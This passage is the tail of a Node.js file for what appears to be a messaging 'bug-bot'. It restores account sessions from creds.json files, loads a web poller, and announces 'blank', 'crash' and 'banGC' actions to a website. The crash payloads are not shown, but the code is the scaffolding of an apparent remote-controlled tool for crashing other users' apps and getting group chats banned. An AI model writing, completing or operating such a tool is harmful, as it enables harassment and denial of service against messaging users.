  withFileTypes: true,
})) {
  if (!entry.isDirectory()) continue;

  const creds = path.join(
    CONFIG.SESSIONS_DIR,
    entry.name,
    'creds.json'
  );

  if (fs.existsSync(creds)) {
    createBugSocket(entry.name).catch(
      error => console.error('[bug-bot] restore:', error.message)
    );
  }
}

try {
  require('./webpoller.js')(BugAPI, {
    secret: CONFIG.POLL_SECRET,
    sessionDir: CONFIG.SESSIONS_DIR,
    label: 'bug',
  });
} catch (error) {
  console.error('[bug-bot] webpoller not loaded:', error.message);
}

console.log(
  `[bug-bot] ready; ${BugAPI.actions.join(', ')} available to website; defaults blank=30 crash=30 banGC=60; sessions: ${CONFIG.SESSIONS_DIR}`
);

setInterval(() => {}, 60 * 60 * 1000);

module.exports = BugAPI;